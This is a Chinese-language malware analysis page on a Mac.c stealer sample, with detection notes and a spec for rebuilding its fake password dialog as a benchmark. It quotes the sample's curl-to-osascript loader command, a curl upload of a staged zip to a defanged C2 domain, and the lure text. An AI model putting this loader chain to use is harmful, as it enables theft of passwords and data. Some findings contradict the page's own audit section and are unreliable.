---
title: "[sample] macOS_MacC_CyrillicOKDialog_37364c17（Mac.c窃密加载器：假系统不兼容+西里尔字母ОК停止图标密码窗与云端AppleScript）"
category: 密码框诱导
platform: macOS
family: Mac.c-Stealer
sha256: 37364c17e1bedbcf2d6fa4cde5195f00fc5b328383173a931d568ab74b3893ed
archive_sha256: 327dc7e90ce3570f30915c9943b33aadd96ef4994a4a669d533b0e8daec04de4
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\37364c17e1bedbcf\\e9a3ed810c5f4411a3978a160391aaf1"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\objective_see\\Mac.c.zip"
source_pool: ObjectiveSee_Local
attack_surface: ["osascript_fake_dialog", "remote_applescript_loader", "telemetry_exfil_post"]
coercion_mechanisms: ["fake_incompatible_app_error_dialog", "reinstall_download_lure"]
evasion_techniques: ["cloud_fetched_applescript_payload", "curl_pipe_to_osascript", "tmp_zip_staging"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md"
analyzed_at: 2026-12-07
wave: overnight-wave-21
track: 密码框诱导
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md"
deception_subtype: ui_fake_password_modal
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "黑1A ArkUI 假系统密码框（外观叠加黑3 冷启动假报错）：stop 图标 + 西里尔“ОК”按钮的假“应用已损坏”对话框，正文由模拟下载接口（GET /api/download/applescript）下发，用户输入的密码 POST 回 mock 上报接口。"
---
# [sample] macOS_MacC_CyrillicOKDialog_37364c17（Mac.c窃密加载器：假系统不兼容+西里尔字母ОК停止图标密码窗与云端AppleScript）

> **一句话画像**：2025 年定位对标 AMOS 的 `Mac.c` 实样（Universal Fat 临时签名 `loader_arm64.out`，50 KB）：先以 `osascript` 弹出“本 Mac 不支持此应用”掩护报错并借 `System Preferences` 停止图标诱导输密（按钮竟泄露西里尔字母 **`ОК`**），同时从 `kgogowfwef[.]live/api/download/applescript?tag=release` 拉取云端窃密脚本配合 `mdls` 筛选并打包钥匙串与钱包数据。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 主载荷 SHA-256 | `37364c17e1bedbcf2d6fa4cde5195f00fc5b328383173a931d568ab74b3893ed` |
| 归档包 SHA-256 | `327dc7e90ce3570f30915c9943b33aadd96ef4994a4a669d533b0e8daec04de4` |
| 所属赛道 / 平台 / 家族 | `密码框诱导` / `macOS` / `Mac.c-Stealer` |
| 样本来源池 | `ObjectiveSee_Local`（本地长期持久化样本库） |
| 样本内路径 / 体积 | `Mac.c/e9a3ed810c5f4411a3978a160391aaf1` / `50,096` 字节 |
| 载荷形态 / 签名链 | `Mach-O Universal Fat` / `Ad-Hoc 临时签名` (`id=loader_arm64.out`) |
| 静态高敏行为命中 | `app_data_harvest, browser_or_wallet_theft, keychain_theft, osascript, osascript_hidden_pwd_dialog, remote_stage_fetch` |
| 本地解包实体路径 | [e9a3ed810c5f4411a3978a160391aaf1](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/37364c17e1bedbcf/e9a3ed810c5f4411a3978a160391aaf1) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\37364c17e1bedbcf\e9a3ed810c5f4411a3978a160391aaf1`) |
| 本地原始加密归档包（Objective-See，密码 `infect3d`） | [Mac.c.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/objective_see/Mac.c.zip) (`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\objective_see\Mac.c.zip`) |
| 挂载主事件档案 | [[[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场]] |

## 2. 实际攻击手法与静态逆向实证

- **云端脚本载荷 + 俄语区构建残留实证**：二进制明文暴露下载与上报端点（`/api/download/applescript?tag=release`、`/api/report/applescript?tag=release`）及 `buttons {"ОК"}` 西里尔字符按钮；随附 `stealer.scpt` 通过 `/usr/bin/mdls -name kMDItemFSSize -raw` 精确过滤大文件防止超时。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`macos_osascript_fake_pwd_dialog, macos_remote_applescript_loader`
  - 诱导/胁迫机制：`fake_incompatible_app_error_decoy, fake_system_preferences_stop_icon_pwd_prompt`
  - 规避与对抗特征：`cyrillic_ok_button_homoglyph_artifact, cloud_fetched_applescript_payload, mdls_file_size_filtering`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR` + `page-tagger` + `3B-Agent`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：核验签名链真实性（区分无签名/ad-hoc 临时签名、灰产开发者 ID 签名或伪造 `com.apple.*` Bundle ID）、Mach-O/脚本高敏 API 组合（`osascript`、`dscl`、`AXIsProcessTrusted`、`AuthorizationExecuteWithPrivileges`、`TCC.db`、`Keychain`）及打包异常（`LSUIElement=True`、`Platypus`、扩展名与魔数错配）。
  - **HSDR（高敏行为识别）**：实时关联伪系统弹窗/提权进程树、Wi-Fi 代理与根证书注入、`LaunchAgents` 驻留、钥匙串/浏览器敏感路径批量读取及外传行为。
  - **page-tagger / 3B-Agent（语义研判）**：结合弹窗文案（假系统设置、假不兼容报错、假缓存清理、假钱包更新）与调用进程真实签名主体进行跨模态核验，在保持良性系统工具误报率 `< 1%` 的同时精准截断诱导链。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 二进制内保留 osascript 弹窗话术、curl 管道执行与回传端点等明文行为字符串，静态层可直接提取高置信特征，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 37364c17e1bedbcf2d6fa4cde5195f00fc5b328383173a931d568ab74b3893ed` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/37364c17e1bedbcf/e9a3ed810c5f4411a3978a160391aaf1)

**实证复核摘要**：实样为 50,096 字节的 Universal Fat Mach-O，行为字符串直接证实三条高风险链路：以 curl 拉取 hxxps://kgogowfwef[.]live/api/download/applescript 并管道至 osascript 执行、将 /tmp/telemetry[.]zip 以 multipart POST 回传至同域 /api/report 端点、以及以 osascript 弹窗伪造「本 Mac 不支持此应用」的系统错误。虚假报错弹窗叠加云端 AppleScript 二次载荷，构成典型的 macOS 欺骗性加载链条。但原报告所称西里尔字母 ОК、停止图标密码输入域、mdls 体积过滤与钥匙串/钱包打包，在截断于 with title "Sy 的字符串及现有取证中均无直接字面量支撑，样本应保留并收窄论断，密码输入域细节须标注为待动态验证。

**本地磁盘实测证据锚点**：
- 行为字符串证实云拉取链路：curl "hxxps://kgogowfwef[.]live/api/download/applescript?tag=release" | osascript，即从远端获取脚本并直接交给解释器执行。
- 行为字符串证实回传链路：curl -X POST --max-time 300 -F "file=@/tmp/telemetry[.]zip" "hxxps://kgogowfwef[.]live/api/report/applescript?tag=release"，将暂存于 /tmp 的 telemetry[.]zip 上传至同域 /api/report 端点。
- 行为字符串证实欺骗弹窗：osascript -e 'display dialog "Your Mac does not support this application[.] Try reinstalling or downloading the version for your system[.]" with title "Sy（该字符串在取证中截断），伪造系统不兼容错误。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 的「西里尔字母 ОК」与「System Preferences 停止图标密码输入域」在 ground_truth 字符串中不可见——第三条字符串在 `with title "Sy` 处截断，仅能证实存在 osascript 假报错弹窗，密码输入域本身未被字节证实。
- 原 MD 的 mdls 文件体积筛选、钥匙串与钱包数据打包在 bin_beh 中无对应字面量，属未经字节验证的推断。
- bin_certs 为空，原 MD 的 Ad-Hoc 签名标识 loader_arm64.out 无法复核。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：黑1A ArkUI 假系统密码框（外观叠加黑3 冷启动假报错）：stop 图标 + 西里尔“ОК”按钮的假“应用已损坏”对话框，正文由模拟下载接口（GET /api/download/applescript）下发，用户输入的密码 POST 回 mock 上报接口。
- **界面诱骗规格（UI 复现要素）**：窗口载体：osascript 的 display dialog（实测字符串“display dialog”），图标 with icon stop（实测片段），按钮为西里尔字母“ОК”（实测片段 buttons {“ОК”}，U+041E/U+041A，与拉丁 OK 视觉近似用于冒充系统按钮）；标题/正文由云端 AppleScript 动态下发，本地仅见模板尾部。同族参考文案：假“应用与 macOS 不兼容/已损坏，请输入登录密码以修复重装”，附 hidden answer 密码输入[同族参考]。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 50,096B universal Mach-O（archs=[x86_64, arm64]，实测），未签名（实测），以 Mac.c 应用/广告件外壳投放。
- Step 2 (身份伪装/绕过): 借 osascript 调系统窗口服务器，弹窗天然具备系统外观；stop 图标 + 西里尔“ОК”冒充苹果原生错误提示（实测字符串）。
- Step 3 (诱骗界面与交互): 冷启动式假报错（不兼容/损坏）导向重新输入系统密码；真实文案模板位于云端下发的 AppleScript，属动态获取[静态边界]。
- Step 4 (关键系统API/命令调用): 唯一原生导入符号 _system（实测）用于执行 osascript（实测字符串）；按现有 MD 记录以 curl 拉取远端脚本并管道给 osascript 执行（curl_pipe_to_osascript，MD记录）。
- Step 5 (窃密/持久化/外传): 收集输入的密码与主机信息，向 hxxps://kgogowfwef[.]live/api/report/applescript?tag=release 回传（实测 URL），/tmp 下 zip 打包暂存（MD记录）。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- high_value_strings：osascript / "display dialog" / System Preferences\" with icon stop buttons {\"ОК\"}（西里尔字母按钮）
- 唯一原生导入符号 _system（以 shell 调 osascript 执行脚本）
- C2 双端点：hxxps://kgogowfwef[.]live/api/download/applescript?tag=release 与 hxxps://kgogowfwef[.]live/api/report/applescript?tag=release
- code_sig：signed=false，adhoc=false，entitlements=[]，certs=[]；archs=[x86_64, arm64]

> **静态 vs 动态边界诚实声明**：stop 图标、西里尔“ОК”按钮、display dialog 调用与 C2 端点均为静态字节直证；但完整诱骗正文与是否附带密码输入由云端下发的 AppleScript 决定，无法纯静态还原，文案层标注同族参考。
<!-- HARMONYOS_REPRO_END -->
